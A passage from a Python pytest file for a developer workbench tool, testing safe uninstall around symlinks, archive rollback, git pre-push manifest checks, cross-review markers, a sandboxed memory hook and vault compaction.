 tp=tmp_path;h=tp/'h';_fast_no_orca(h);e=_ec(h);_inst_ok(e);_b=tp/'outside';_b.mkdir();_d=_b/'SKILL.md';_d.write_text('OUTSIDE_SAFE\n');_c=h/'.agents/skills/cross-review';(_c/'SKILL.md').unlink();_c.rmdir();_c.mkdir();(_c/'sub').symlink_to(_b);_a=h/'.agents/skills/retired-old-skill';_a.mkdir(parents=True);(_a/'SKILL.md').write_text('# retired\n');(_a/'custom.md').write_text('KEEP_RETIRED_CUSTOM\n');mf=h/'.local/share/factorio-workbench/install-state.json';_e=json.loads(mf.read_text());_e['skills'].append(str(_a));_e.setdefault('skill_files',{})[str(_c)]={'sub/SKILL.md':'a'*64};_e['skill_files'][str(_a)]={'SKILL.md':__import__('hashlib').sha256(b'# retired\n').hexdigest()};mf.write_text(json.dumps(_e));assert _rc0([str(REPO/'install.sh'),'uninstall'],e);assert _d.read_text()=='OUTSIDE_SAFE\n' and(_a/'custom.md').read_text()=='KEEP_RETIRED_CUSTOM\n' and(not(_a/'SKILL.md').exists())

def test_fast_r46_archive_before_cleanup_dest_mutation(tmp_path):
 tp=tmp_path;am=_load_script('arch_r46',REPO/'bin'/'wb-archive-lab');v=tp/'vault';(v/'Plans').mkdir(parents=True);s=tp/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');st=tp/'st'
 def _corrupt_pub():
  (d/'ok.txt').unlink()
 old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(tp),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st)})
 try:rc=am.main([str(s),str(d),'--overwrite'],_before_cleanup_hook=_corrupt_pub)
 finally:
  for k,val in old_e.items():
   if val is None:os.environ.pop(k,None)
   else:os.environ[k]=val
 assert rc==2 and any((p.read_text()=='PRECIOUS_OLD\n' for p in tp.rglob('old.txt')))

def test_fast_r46_vault_manifest_enforced_and_deep_nested_repo(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;h=tp/'h';_fast_no_orca(h);e=_ec(h);rg=REAL_GIT;_a=h/'projects/company/product/team/group/service/sub/repo';_a.parent.mkdir(parents=True)
 _g(rg,tp,e,'init','-q','-b','main',str(_a));_stub(_a/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_inst_ok(e)
 assert _run_t([rg,'-C',str(_a),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((_a/'.git/hooks').resolve())
 v=h/'vault';vb=tp/'vb.git';_init_bare(vb,e);_g(rg,tp,e,'init','-q','-b','main',str(v));_setup_repo_cfg(v,vb,e);(v/'Note.md').write_text('# ok\n');_gac(v,e,'n','Note.md')
 ho=_run_t([rg,'-C',str(v),'rev-parse','HEAD'],e).stdout.strip();cfg={'vault_dir':str(v)}
 assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {ho} refs/heads/main {'0'*40}\n".encode(),env=e,cfg=cfg)[0]==0
 (v/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files':['gone.png'],'assets':[{'path':'gone.png','sha256':'b'*64,'bytes':10,'executable':False}]}));_gac(v,e,'bad','ARCHIVE_MANIFEST.json')
 ho2=_run_t([rg,'-C',str(v),'rev-parse','HEAD'],e).stdout.strip()
 assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {ho2} refs/heads/main {ho}\n".encode(),env=e,cfg=cfg)[0]!=0

def test_fast_w1_r2_blocker_consumes_r1_receipt(tmp_path):
 tp=tmp_path;cr=_load_script('cr_r46w1',REPO/'bin'/'cross-review');f=tp/'plan.md';f.write_text('# Plan\n');nf=tp/'n.md';nf.write_text('notes\n');st=tp/'st';_a=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_STATE']=str(st)
 try:
  cr.write_marker([str(f)],'codex','plan','Verdict: ISSUES\n### Major\n- fix x\n',round_num=1,verdict='issues',has_blockers=False,opposite_family_ok=True);assert cr._has_prior_round1_evidence('plan','','',[str(f)],str(nf))is True;cr.write_marker([str(f)],'codex','plan','Verdict: ISSUES\n### Blocker\n- broken y\n',round_num=2,verdict='issues',has_blockers=True,opposite_family_ok=True);assert cr._has_prior_round1_evidence('plan','','',[str(f)],str(nf))is False
 finally:
  if _a is None:
   os.environ.pop('FACTORIO_WB_STATE',None)
  else:
   os.environ['FACTORIO_WB_STATE']=_a

def test_fast_w3_w5_w6_w7_subsystem_smoke(tmp_path:Path):
 tp=tmp_path;import sys as _sys,time as _tm
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbhook as _wbh,wbmemory as _wbm,wbvault as _wbv;wbr=_load_script('wbr_fw3',REPO/'bin'/'wb-run');wbs=_load_script('wbs_fw7',REPO/'bin'/'wb-status')
 _f=wbr.extract_selected_adapter_records('INFO bevy_render::renderer: AdapterInfo { name: "llvmpipe", device_type: Cpu, driver: "llvmpipe", backend: Vulkan }')
 assert wbr.verify_adapter_records('bevy-lavapipe',_f)[0]is True and wbr.verify_adapter_records('bevy-vulkan',_f)[0]is False
 md=tp/'mem';md.mkdir(mode=0o700);(md/'m1.md').write_text('---\nname: Subagent slicing\ntype: feedback\nscope: global\ntags: subagent, worker\n---\nSplit subagent tracks touching >5 files.\n')
 _a=_load_script('mi_fw5',REPO/'hooks'/'memory-inject.py');_b=os.environ.get('FACTORIO_WB_MEMORY_DIR');_c=os.environ.get('WB_REVIEW_SANDBOX');_d=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_MEMORY_DIR']=str(md);os.environ['FACTORIO_WB_STATE']=str(tp/'mst');os.environ['WB_REVIEW_SANDBOX']='1'
 try:
  assert _a.handle({'event':'prompt','prompt':'spawn subagent','session_id':'s1'})is None
  os.environ.pop('WB_REVIEW_SANDBOX',None)
  assert _a.handle({'event':'prompt','prompt':'spawn subagent','session_id':'s1'})is not None
 finally:
  for k_m,v_m in(('FACTORIO_WB_MEMORY_DIR',_b),('WB_REVIEW_SANDBOX',_c),('FACTORIO_WB_STATE',_d)):
   if v_m is None:os.environ.pop(k_m,None)
   else:os.environ[k_m]=v_m
 vd=tp/'vault';(vd/'Projects').mkdir(parents=True);(vd/'Projects/T.md').write_text('# T\n## Next session (start here)\n- **2026-12-27 | Keep**\n  ```md\n  - **2026-12-01 | InsideFence**\n  ```\n- **2026-12-10 | ArchiveMe**\n')
 _h,_=_wbv.compact_project(str(vd),'T');assert _h==0 and 'InsideFence' in(vd/'Projects/T.md').read_text()and 'ArchiveMe' in(vd/'Projects/T - History.md').read_text()
 _g=tp/'timings.log';now_s=_tm.strftime('%Y-%m-%dT%H:%M:%S');_g.write_text(''.join(f'{now_s}\twait-guard.sh\tpre_tool\tquiet\t0\t1.2\t0.4\n' for _ in range(9000)))
 assert _wbh.timing_summary(hours=24,path=str(_g),deadline_mono=_tm.perf_counter()-0.01)is None
 _e=wbs._Deadline(_tm.perf_counter()-1.0,10.0,deep=False);rt_lines=wbs.section_runtime({'vault_dir':str(vd)},dl=_e)
 assert any('deferred' in ln for ln in rt_lines)
